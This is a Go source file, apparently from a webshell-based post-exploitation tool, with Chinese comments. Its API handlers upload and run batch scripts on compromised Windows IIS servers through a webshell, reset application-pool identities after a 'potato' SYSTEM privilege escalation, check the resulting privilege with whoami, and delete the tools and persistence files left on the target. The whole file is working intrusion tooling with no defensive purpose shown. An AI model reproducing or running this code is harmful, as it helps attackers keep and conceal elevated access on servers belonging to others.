package api

import (
	"aspartame/internal/engine"
	"aspartame/internal/engine/potato"
	"aspartame/internal/engine/privesc"
	"context"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"strings"
	"time"
)

// handlePotatoRestore 处理 POST /api/potato/restore：把应用池身份改回原值。
func (s *Server) handlePotatoRestore(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		methodNotAllowed(w, http.MethodPost)
		return
	}
	if !s.toolReady(w) {
		return
	}
	var req struct {
		Name     string `json:"name"`
		AppPool  string `json:"appPool"`
		Identity string `json:"identity"`
		UserName string `json:"userName"`
	}
	if err := json.NewDecoder(io.LimitReader(r.Body, 1<<20)).Decode(&req); err != nil {
		writeError(w, http.StatusBadRequest, "bad_json", "请求体不是合法 JSON")
		return
	}
	card := s.cardByName(w, r, req.Name)
	if card == nil {
		return
	}
	pool := strings.TrimSpace(req.AppPool)
	identity := strings.TrimSpace(req.Identity)
	if pool == "" || !potato.ValidIdentity(identity) {
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": "应用池或原身份无效"})
		return
	}
	if strings.ContainsAny(pool, "\"\r\n&|") || len(pool) > 256 {
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": "应用池名称不合法"})
		return
	}
	ctx, cancel := context.WithTimeout(r.Context(), 4*time.Minute)
	defer cancel()
	tid := transferID(r)
	env := potato.Detect(ctx, s.toolRunner(card, 15*time.Second), s.ensureCardOS(ctx, card))
	if !env.Windows {
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": "目标不是 Windows"})
		return
	}
	dir, err := s.potatoPrepareDir(ctx, card, potatoDirCandidates("", card, env))
	if err != nil {
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": err.Error()})
		return
	}
	id := randomHex(6)
	batPath := privesc.RemoteJoin(dir, "rb_"+id+".bat")
	outFile := privesc.RemoteJoin(dir, "ro_"+id+".txt")
	doneFile := privesc.RemoteJoin(dir, "rd_"+id+".txt")
	defer s.potatoDelete(ctx, card, batPath, outFile, doneFile)
	batch := potato.BuildPersistBatch(potato.PersistBatch{
		AppPool: pool, Identity: identity, UserName: strings.TrimSpace(req.UserName),
		OutFile: winPath(outFile), DoneFile: winPath(doneFile), DelaySeconds: 4,
	})
	if res := s.potatoUpload(ctx, card, batPath, batch, tid); !res.Success {
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": "上传恢复脚本失败: " + res.Message})
		return
	}
	start := `start "" /b cmd /c ` + potato.QuoteWin(winPath(batPath))
	resp := s.engine.Exec(ctx, card, start, engine.ExecOptions{Timeout: 30 * time.Second})
	if resp == nil || !resp.OK {
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": "启动恢复脚本失败（当前 webshell 可能不是 SYSTEM）"})
		return
	}
	// 批处理会先固定身份、延迟 4 秒再回收；等完成标记出现后再确认新 worker 的身份。
	if _, ok := s.potatoWaitText(ctx, card, doneFile, 45*time.Second); !ok {
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": "恢复脚本未写完完成标记（appcmd 可能被拦截）"})
		return
	}
	time.Sleep(3 * time.Second)
	who, ok := s.potatoWhoAmINow(ctx, card, 8)
	who = strings.TrimSpace(who)
	success := ok
	message := "已恢复应用池；当前身份: " + who
	if ok && identity != "LocalSystem" && potato.IsSystemUser(who) {
		success = false
		message = "恢复脚本已执行，但当前仍是 SYSTEM（检查 appcmd 输出或应用池策略）"
	}
	if !ok {
		message = "恢复脚本已提交，但回收后无法连接目标确认身份"
	}
	writeJSON(w, http.StatusOK, map[string]any{
		"success": success, "message": message, "whoami": who,
		"output": s.potatoReadText(ctx, card, outFile),
	})
}

// handlePotatoCleanup 处理 POST /api/potato/cleanup：删除目标端工具与结果文件。
func (s *Server) handlePotatoCleanup(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		methodNotAllowed(w, http.MethodPost)
		return
	}
	if !s.toolReady(w) {
		return
	}
	var req struct {
		ID string `json:"id"`
	}
	if err := json.NewDecoder(io.LimitReader(r.Body, 1<<20)).Decode(&req); err != nil {
		writeError(w, http.StatusBadRequest, "bad_json", "请求体不是合法 JSON")
		return
	}
	job := s.potatoJobGet(strings.TrimSpace(req.ID))
	if job == nil {
		writeJSON(w, http.StatusOK, map[string]any{"success": true, "message": "任务已不存在"})
		return
	}
	job.mu.Lock()
	if job.Stage != potatoStageDone && job.Stage != potatoStageFailed {
		job.mu.Unlock()
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": "任务仍在执行，请等结束后再清理"})
		return
	}
	paths := []string{
		job.RemoteTool, job.BatPath, job.ToolLog, job.WhoFile, job.OutFile, job.ExitFile,
		job.PersistOut, job.PersistDone, job.PersistOrig, job.PersistUser, job.PersistBat, job.PersistLog,
	}
	cardName := job.Card
	job.mu.Unlock()
	ctx, cancel := context.WithTimeout(r.Context(), 90*time.Second)
	defer cancel()
	card, err := s.engine.Card(ctx, cardName)
	if err != nil {
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": "读取卡片失败: " + err.Error()})
		return
	}
	deleted := 0
	for _, p := range paths {
		if strings.TrimSpace(p) == "" {
			continue
		}
		if res := s.engine.Files().Delete(ctx, card, p, false); res.Success {
			deleted++
		}
	}
	writeJSON(w, http.StatusOK, map[string]any{
		"success": true, "message": fmt.Sprintf("已清理目标端文件（%d 个）", deleted),
	})
}

// ---- 通用小工具 ----
